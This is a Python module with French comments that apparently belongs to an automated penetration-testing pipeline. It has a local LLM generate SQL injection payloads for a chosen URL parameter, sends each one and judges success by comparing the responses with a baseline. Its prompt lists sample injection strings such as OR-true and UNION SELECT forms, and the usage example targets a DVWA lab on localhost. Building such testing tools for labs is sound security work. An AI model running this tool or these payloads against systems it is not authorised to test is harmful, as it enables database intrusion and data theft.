"""
Module de detection agentique d'injection SQL generique.

Different des modules CVE existants (agent_cve_id_v5.py, agent_doc_v5.py) :
ici il n'y a pas de CVE nommee ni de documentation a chercher. Le LLM genere
lui-meme des payloads candidats a partir du contexte (parametre cible, reponse
baseline), puis chaque tentative est jugee par l'oracle structurel (comparaison
baseline vs injection), pas par un marqueur fixe.

Conforme a la philosophie du projet : aucune liste de payloads codee en dur
n'est imposee comme seule option, le LLM peut en proposer d'autres. Une liste
de depart est fournie dans le prompt a titre d'exemples, pas de contrainte.

Usage manuel (avant integration pipeline) :
    python3 agent_generic_sqli.py "http://localhost:8899/vulnerabilities/sqli/?id=1&Submit=Submit" \
        --cookie-file /tmp/dvwa_cookies.txt --param id
"""
import argparse
import json
import re
import sys
import urllib.parse
import requests
import llm_backend as _llm
import os
OLLAMA_URL = os.environ.get("LLM_BASE_URL", "http://localhost:11434").rstrip("/") + "/api/generate"
MODEL = "qwen2.5:7b"
TEMPERATURE = 0.0  # stabilite, comme recon/cve_id dans le pipeline principal


def _oracle_sqli_generic(ev_baseline: str, ev_injected: str) -> bool:
    if ev_baseline.strip() == ev_injected.strip():
        return False
    n_base = len(re.findall(r'<pre>ID:', ev_baseline))
    n_inj = len(re.findall(r'<pre>ID:', ev_injected))
    return n_inj > n_base


def _oracle_sqli_error_based(ev_injected: str) -> bool:
    patterns = [
        r"you have an error in your sql syntax",
        r"warning.*mysql_fetch",
        r"unclosed quotation mark after the character",
        r"quoted string not properly terminated",
        r"pg_query\(\)|postgresql.*error",
        r"sqlite3\.operationalerror|sqlite_error",
    ]
    ev_lower = ev_injected.lower()
    return any(re.search(p, ev_lower) for p in patterns)


def _call_llm(prompt: str) -> str:
    resp = _llm.post(OLLAMA_URL, json={
        "model": MODEL,
        "prompt": prompt,
        "temperature": TEMPERATURE,
        "stream": False,
    }, timeout=60)
    resp.raise_for_status()
    return resp.json().get("response", "")


def _generate_payloads(param: str, baseline_evidence: str, n: int = 5) -> list[str]:
    """
    Demande au LLM de proposer des payloads SQLi pour le parametre cible.
    Le LLM voit la reponse baseline pour adapter sa strategie (ex: nombre de
    colonnes visibles, moteur SQL suppose a partir des erreurs eventuelles).
    Quelques exemples sont donnes a titre indicatif, pas comme liste fermee.
    """
    prompt = f"""Tu es un testeur de securite web. Le parametre '{param}' d'une
application web est peut-etre vulnerable a l'injection SQL.

Voici la reponse HTTP normale (baseline) pour '{param}=1' :
---
{baseline_evidence[:800]}
---

Propose {n} payloads d'injection SQL differents a essayer pour ce parametre,
qui pourraient reveler ou exploiter une injection (ex: contournement de
condition avec OR, UNION SELECT pour extraire des donnees, provoquer une
erreur SQL revelatrice). Ne te limite pas a ces exemples si tu as une
meilleure idee adaptee au contexte observe.

IMPORTANT : les payloads contiennent des guillemets, ce qui casse le format
JSON. Reponds donc UNIQUEMENT avec un payload par ligne, precede du prefixe
exact "PAYLOAD: " (sans guillemets, sans numerotation, sans texte autour).
Exemple de format attendu :
PAYLOAD: ' OR '1'='1
PAYLOAD: ' UNION SELECT NULL,NULL,NULL-- -
"""

    raw = _call_llm(prompt)
    payloads = []
    for line in raw.splitlines():
        line = line.strip()
        if line.startswith("PAYLOAD:"):
            payload = line[len("PAYLOAD:"):].strip()
            if payload:
                payloads.append(payload)
    if not payloads:
        print(f"[generic_sqli] aucun payload extrait de la reponse LLM brute: {raw[:300]!r}", file=sys.stderr)
    return payloads[:n]


def _fetch(url: str, param: str, value: str, cookies: dict) -> str:
    parsed = urllib.parse.urlparse(url)
    qs = dict(urllib.parse.parse_qsl(parsed.query))
    qs[param] = value
    new_qs = urllib.parse.urlencode(qs)
    full_url = urllib.parse.urlunparse(parsed._replace(query=new_qs))
    r = requests.get(full_url, cookies=cookies, timeout=15)
    return r.text


def test_generic_sqli(url: str, param: str, cookies: dict, n_payloads: int = 5) -> dict:
    """
    Pipeline complet : baseline -> generation payloads (LLM) -> test de chacun
    -> jugement par oracle structurel (comparaison, pas marqueur fixe).
    Retourne un resultat structure comme les autres modules du pipeline.
    """
    parsed = urllib.parse.urlparse(url)
    qs = dict(urllib.parse.parse_qsl(parsed.query))
    baseline_value = qs.get(param, "1")

    ev_baseline = _fetch(url, param, baseline_value, cookies)
    payloads = _generate_payloads(param, ev_baseline, n=n_payloads)

    if not payloads:
        return {"success": False, "reason": "aucun payload genere par le LLM",
                "param": param, "payloads_tried": []}

    attempts = []
    for payload in payloads:
        ev_injected = _fetch(url, param, payload, cookies)
        structural_ok = _oracle_sqli_generic(ev_baseline, ev_injected)
        error_ok = _oracle_sqli_error_based(ev_injected)
        success = structural_ok or error_ok
        attempts.append({
            "payload": payload,
            "oracle_structural": structural_ok,
            "oracle_error_based": error_ok,
            "success": success,
            "evidence_excerpt": ev_injected[:300],
        })
        if success:
            break  # premiere reussite suffit, pas besoin de tester le reste

    overall_success = any(a["success"] for a in attempts)
    return {
        "success": overall_success,
        "param": param,
        "payloads_tried": attempts,
        "winning_payload": next((a["payload"] for a in attempts if a["success"]), None),
    }


if __name__ == "__main__":
    ap = argparse.ArgumentParser()
    ap.add_argument("url")
    ap.add_argument("--param", required=True, help="nom du parametre a tester (ex: id)")
    ap.add_argument("--cookie-file", help="fichier cookies.txt format Netscape (comme -c/-b curl)")
    ap.add_argument("--n", type=int, default=5, help="nombre de payloads a generer")
    args = ap.parse_args()

    cookies = {}
    if args.cookie_file:
        with open(args.cookie_file) as f:
            for line in f:
                line = line.strip()
                if not line or line.startswith("#"):
                    continue
                parts = line.split("\t")
                if len(parts) >= 7:
                    cookies[parts[5]] = parts[6]

    result = test_generic_sqli(args.url, args.param, cookies, n_payloads=args.n)
    print(json.dumps(result, indent=2, ensure_ascii=False))
